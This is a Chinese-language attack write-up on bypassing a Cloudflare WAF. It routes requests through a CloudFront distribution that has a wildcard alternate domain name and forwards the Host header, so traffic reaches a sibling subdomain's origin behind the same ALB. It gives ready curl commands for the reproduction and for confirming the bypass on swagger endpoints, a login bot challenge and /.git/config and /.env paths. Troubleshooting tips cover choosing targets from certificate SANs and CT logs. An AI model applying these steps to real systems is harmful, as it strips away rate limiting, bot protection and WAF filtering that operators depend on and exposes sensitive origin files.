# CloudFront 通配备用域名 + Host 透传 → 绕过兄弟子域前置的 Cloudflare WAF

## 一句话结论
某 CloudFront 分发若把 `*.主域` 配成 Alternate Domain Name（ADN），且 origin request policy 会把 viewer 的 `Host` 原样转发到上游，
则访问该分发自己的域名、只加 `Host: <兄弟子域>.主域`，请求就会被送到同一上游 ALB 上该兄弟子域对应的生产源站 ——
前置在那台子域前面的 Cloudflare/WAF/限速/人机挑战全部被跳过。

## 前置条件（缺一不可）
1. CloudFront 分发配置了通配备用域名 `*.主域`（常见于“备用/迁移域名”残留）；
2. origin request policy 含 Host（AWS 托管策略 `AllViewer`，或自定义策略保留 Host）；若是 `AllViewerExceptHostHeader` 则不成立；
3. 兄弟子域与该入口子域解析到同一个 ALB（同一组按 Host 精确路由的 vhost/规则）；
4. TLS SNI 仍用入口域名（curl 直接用入口 URL 即可；不要用 --resolve 改 SNI）。

## 最小复现（三发对照，全过才算成立）
变量：CF_HOST=自己的 CloudFront 入口域名；SIB=兄弟子域完整域名；DOMAIN=主域；ORIGIN_IP=直连对照用的源站 IP。
每一发都 `curl -sk --http1.1 --noproxy '*'`，间隔 ≥4s。

### ① 基线：入口域名自己的源站
```bash
curl -sk --http1.1 --noproxy '*' -o base.body -D base.hdr \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "https://$CF_HOST/"
```
→ 期望入口应用自己的响应（本实例 404/22B `{"detail":"Not Found"}`），头里有 `X-Cache: Miss from cloudfront` / `Via: ...cloudfront.net`。

### ② 兄弟 Host：应被路由到兄弟子域生产源站
```bash
curl -sk --http1.1 --noproxy '*' -o sib.body -D sib.hdr \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n' \
  -H "Host: $SIB" "https://$CF_HOST/"

# 直连源站对照（SNI=Host=兄弟子域）
curl -sk --http1.1 --noproxy '*' --resolve "$SIB:443:$ORIGIN_IP" \
  -o direct.body -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "https://$SIB/"
sha256sum sib.body direct.body
```
→ 期望两者逐字节一致（仅 traceId/时间类字段可能不同）。

### ③ 随机 Host：证明确实按 Host 在 ALB 路由
```bash
curl -sk --http1.1 --noproxy '*' -H "Host: random-zzz999.$DOMAIN" \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n' "https://$CF_HOST/"
```
→ 期望 503、content-length: 0（awselb：没有匹配的 Host 规则），而不是入口应用的 404。

## 效果验证（证明绕过的是 WAF，不是换了个 404）
- 被 CF 403 的接口：公网直连 `https://$SIB/swagger/v1/swagger.json` → 403 + 固定大小 CF 页（`Server: cloudflare`）；
  经入口 `-H "Host: $SIB" https://$CF_HOST/swagger/v1/swagger.json` → 200 + 完整 OpenAPI JSON。
- 认证端点的人机挑战：公网 `POST https://$SIB/login` → 403 + "Just a moment..." 挑战页；
  经入口同请求 → 直接命中源站（405 + nginx 版本头），说明 CF 的 WAF、速率限制、bot 防护全部不生效。
- 敏感路径：`/.git/config`、`/.env` 等从 CF 403 变为源站 200（按目标实际状态判断）。

## 常见失败原因
- 兄弟 Host 仍回入口应用自己的响应 → origin request policy 没转发 Host（`AllViewerExceptHostHeader`），换其他入口分发/其他子域试。
- CloudFront 直接 403 + 小 HTML → 该 Host 不在分发的 ADN 里（没有通配，或通配只覆盖一层）。
- 503 → 到了 ALB 但没有该 Host 的路由规则：机制可用但选错兄弟子域；从证书 SAN / CT / 子域枚举里换一个。
- TLS/SAN 错误 → 用 `--resolve` 把 SNI 改成了目标子域；保持 URL=入口域名、只改 Host 头。
- 走了本机代理 → 代理按 Host 二次分流，造出假 403/假 200；必须 `--noproxy '*'`。

## 边界
- 只改 Host 头不获得任何凭据；能读什么取决于兄弟子域源站自身的授权。
- 随机/非 `*.主域` 的 Host（例如某个 ALB 的 amazonaws.com 名）会被 CloudFront 403，不能当万能代理。